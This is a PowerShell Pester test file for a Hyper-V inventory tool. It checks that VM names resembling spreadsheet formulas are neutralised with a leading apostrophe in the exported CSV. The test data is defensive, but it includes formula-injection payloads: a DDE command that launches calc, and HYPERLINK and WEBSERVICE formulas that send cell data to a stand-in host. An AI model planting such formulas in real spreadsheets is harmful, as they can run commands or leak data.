# Security (C16 of 2.0.1): the VM list for Excel. A VM named like a formula stands in HyperV-Node.vms.csv with an apostrophe in front;
# numbers and true/false are untouched; the columns and their order are those of 2.0.0. ConvertTo-ListCell with a table. After the
# second review: spaces before the sign and the wide forms of the four signs get the apostrophe too; a dash alone (the scan's
# "nothing to compare with") stays as it is. ASCII only.

BeforeDiscovery {
    . (Join-Path $PSScriptRoot 'Helpers/Extra.Security.ps1')
    $formulas = @(
        @{ Label = 'a hyperlink'; Text = '=HYPERLINK("https://x.example/?"&C2&D2,"details")' }
        @{ Label = 'a web service'; Text = '=WEBSERVICE("https://x.example/"&C3)' }
        @{ Label = 'a plus'; Text = '+1' }, @{ Label = 'a minus'; Text = '-1' }, @{ Label = 'an at sign'; Text = '@SUM(A1:A9)' }
        @{ Label = 'an equals sign alone'; Text = '=' }, @{ Label = 'two minus signs'; Text = '--' }
        @{ Label = 'a DDE command'; Text = "=cmd|' /C calc'!A0" }, @{ Label = 'a tab first'; Text = (Join-SecText 0x09 '=1+1') }
        @{ Label = 'a carriage return first'; Text = (Join-SecText 0x0D '=1+1') }, @{ Label = 'a line feed first'; Text = (Join-SecText 0x0A '=1+1') }
        @{ Label = 'a plus and a command'; Text = '+cmd|calc' }
        @{ Label = 'a space before an equals sign'; Text = ' =1' }, @{ Label = 'three spaces before a plus'; Text = '   +cmd|calc' }
        @{ Label = 'a space before a minus alone'; Text = ' -' }, @{ Label = 'a space before an at sign'; Text = ' @SUM(1)' }
        @{ Label = 'a no-break space before an equals sign'; Text = (Join-SecText 0xA0 '=1') }
        @{ Label = 'a space and a tab before an equals sign'; Text = (Join-SecText ' ' 0x09 '=1') }
        @{ Label = 'a wide equals sign'; Text = (Join-SecText 0xFF1D '1+1') }, @{ Label = 'a wide plus'; Text = (Join-SecText 0xFF0B '1') }
        @{ Label = 'a wide minus'; Text = (Join-SecText 0xFF0D '1') }, @{ Label = 'a wide at sign'; Text = (Join-SecText 0xFF20 'SUM(1)') }
        @{ Label = 'a space before a wide equals sign'; Text = (Join-SecText ' ' 0xFF1D '1') }
    )
    $plain = @(@{ Text = 'VM01' }, @{ Text = 'APP-SQL01' }, @{ Text = 'a=b' }, @{ Text = '1+1' }, @{ Text = 'x-y' }, @{ Text = 'me@x' },
        @{ Text = '' }, @{ Text = "'=1" }, @{ Text = 'AZL-N1' }, @{ Text = '-' }, @{ Text = ' ' }, @{ Text = 'a =1' },
        @{ Text = (Join-SecText 'a' 0xFF1D '1') }, @{ Text = (Join-SecText 0xFF21 '=') })
}

BeforeAll {
    . (Join-Path $PSScriptRoot 'Helpers/Load.ps1')
    $script:Header = '"side","computer","name","id","state","running","version","generation","cpu","cpuUsage","memoryGB","memAssignedGB","memDemandGB",' +
        '"dynamic","memMinGB","memMaxGB","memNeedGB","disks","diskGB","usedGB","passThrough","sharedDisk","switches","vlans","checkpoints",' +
        '"clustered","compat","compatMode","tpm","devices","iso","replication","platform","flags","blockers","movable","counted","otherSide"'
}
AfterAll { Restore-HVEnvironment }

Describe 'ConvertTo-ListCell' {
    It 'puts an apostrophe in front of <Label>' -ForEach $formulas { ConvertTo-ListCell -Value $Text | Should -BeExactly ("'" + $Text) }
    It 'leaves the text <Text> as it is' -ForEach $plain { ConvertTo-ListCell -Value $Text | Should -BeExactly $Text }
    It 'leaves a number, a true or false, a date and nothing as they are, with their type' {
        $minusOne = -1; $sixteen = 16; $half = -2.5; $big = [int64]-5
        (ConvertTo-ListCell -Value $minusOne).GetType().Name | Should -Be 'Int32'
        ConvertTo-ListCell -Value $minusOne | Should -Be -1
        (ConvertTo-ListCell -Value $sixteen).GetType().Name | Should -Be 'Int32'
        (ConvertTo-ListCell -Value $half).GetType().Name | Should -Be 'Double'
        (ConvertTo-ListCell -Value $big).GetType().Name | Should -Be 'Int64'
        ConvertTo-ListCell -Value $true | Should -BeTrue
        ConvertTo-ListCell -Value $false | Should -BeFalse
        ConvertTo-ListCell -Value $null | Should -BeNullOrEmpty
        ConvertTo-ListCell -Value ([datetime]'2026-12-08') | Should -Be ([datetime]'2026-12-08')
    }
    It 'a text that starts with an apostrophe is a text already: a second call adds nothing' {
        ConvertTo-ListCell -Value (ConvertTo-ListCell -Value '=1') | Should -BeExactly "'=1"
    }
    It 'a dash alone stays a dash, and stays a text' {
        $dash = ConvertTo-ListCell -Value '-'
        $dash | Should -BeExactly '-'
        $dash.GetType().Name | Should -Be 'String'
    }
}

Describe 'ConvertTo-ListRow' {
    It 'keeps the columns and their order, and makes only the texts safe' {
        $row = [pscustomobject][ordered]@{ side = 'cluster'; name = '=1+1'; cpu = 4; running = $true; switches = '@x'; vlans = ''; delta = -3 }
        $out = ConvertTo-ListRow -Row $row
        @($out.PSObject.Properties.Name) | Should -Be @('side', 'name', 'cpu', 'running', 'switches', 'vlans', 'delta')
        $out.name | Should -BeExactly "'=1+1"
        $out.switches | Should -BeExactly "'@x"
        $out.cpu | Should -Be 4
        $out.running | Should -BeTrue
        $out.delta | Should -Be -3
        $out.side | Should -BeExactly 'cluster'
    }
    It 'the dash that the scan writes for "nothing to compare with" stays as it is; a wide sign gets the apostrophe' {
        $wide = Join-SecText 0xFF1D 'x'
        $row = [pscustomobject][ordered]@{ side = 'host'; name = 'VM01'; switches = $wide; otherSide = '-' }
        $out = ConvertTo-ListRow -Row $row
        $out.otherSide | Should -BeExactly '-'
        $out.switches | Should -BeExactly ("'" + $wide)
        $out.name | Should -BeExactly 'VM01'
    }
}

Describe 'Phase 3 writes the VM list with the names made safe' {
    BeforeEach {
        Reset-HV -Kind 'ended'
        Install-HVMocks
        Install-HVMocksExtraScan
        Initialize-HVScanWorld
        Set-HVAnswers @('n')
        $script:Csv = Join-Path (Get-HVFolder) 'HyperV-Node.vms.csv'
    }

    It 'a VM named with <Label> stands with an apostrophe in front, and is the only change in its row' -ForEach $formulas {
        $global:HVWorld.Nodes['azl-n1.corp.example'].VMs = @((New-HVClusterVm -Name $Text -Cpu 6), (New-HVClusterVm -Name 'PLAIN01' -Cpu 3))
        Invoke-HVTestScan | Should -BeIn @(0, 1)
        $rows = @(Import-Csv -LiteralPath $script:Csv -UseCulture)
        @($rows | Where-Object { $_.name -ceq ("'" + $Text) }).Count | Should -Be 1
        @($rows | Where-Object { $_.name -ceq $Text }).Count | Should -Be 0
        @($rows | Where-Object { $_.name -ceq ("'" + $Text) })[0].cpu | Should -Be '6'
        @($rows | Where-Object { $_.name -ceq 'PLAIN01' })[0].cpu | Should -Be '3'
    }
    It 'no field of the file starts with a formula sign, a tab or a line break, as a text' {
        $names = @('=HYPERLINK("x")', '+1', '-1', '@SUM(1)', (Join-SecText 0x09 'x'), (Join-SecText 0x0D 'y'))
        $global:HVWorld.Nodes['azl-n1.corp.example'].VMs = @($names | ForEach-Object { New-HVClusterVm -Name $_ -Switch $_ })
        $global:HVWorld.Nodes['azl-n2.corp.example'].VMs = @()
        Invoke-HVTestScan | Should -BeIn @(0, 1)
        $rows = @(Import-Csv -LiteralPath $script:Csv -UseCulture)
        foreach ($row in $rows) {
            foreach ($cell in $row.PSObject.Properties) {
                "$($cell.Value)" | Should -Not -Match '\A[=+\-@\t\r\n]' -Because "$($cell.Name) of $($row.name)"
            }
        }
        @($rows | Where-Object { $_.switches -ceq "'=HYPERLINK(""x"")" }).Count | Should -BeGreaterThan 0
    }
    It 'a VM of this host named like a formula is safe too' {
        $global:HVWorld.HostVMs = @((New-HVClusterVm -Name '=2+2' -State 'Off' -Clustered $false -Dir 'V:\Hyper-V'))
        Invoke-HVTestScan | Should -BeIn @(0, 1)
        $rows = @(Import-Csv -LiteralPath $script:Csv -UseCulture)
        @($rows | Where-Object { $_.side -eq 'host' -and $_.name -ceq "'=2+2" }).Count | Should -Be 1
    }
    It 'the columns and their order are those of 2.0.0, and the ordinary rows are as they were' {
        Invoke-HVTestScan | Should -BeIn @(0, 1)
        $lines = @(Get-Content -LiteralPath $script:Csv -Encoding UTF8)
        $lines[0] | Should -BeExactly $script:Header
        $rows = @(Import-Csv -LiteralPath $script:Csv -UseCulture)
        $sql = @($rows | Where-Object { $_.name -ceq 'APP-SQL01' })[0]
        $sql.side | Should -Be 'cluster'
        $sql.cpu | Should -Be '16'
        $sql.running | Should -Be 'True'
        $sql.dynamic | Should -Be 'False'
        $sql.vlans | Should -Be '210'
        @($rows | Where-Object { "$($_.name)".StartsWith("'") }).Count | Should -Be 0
    }
}
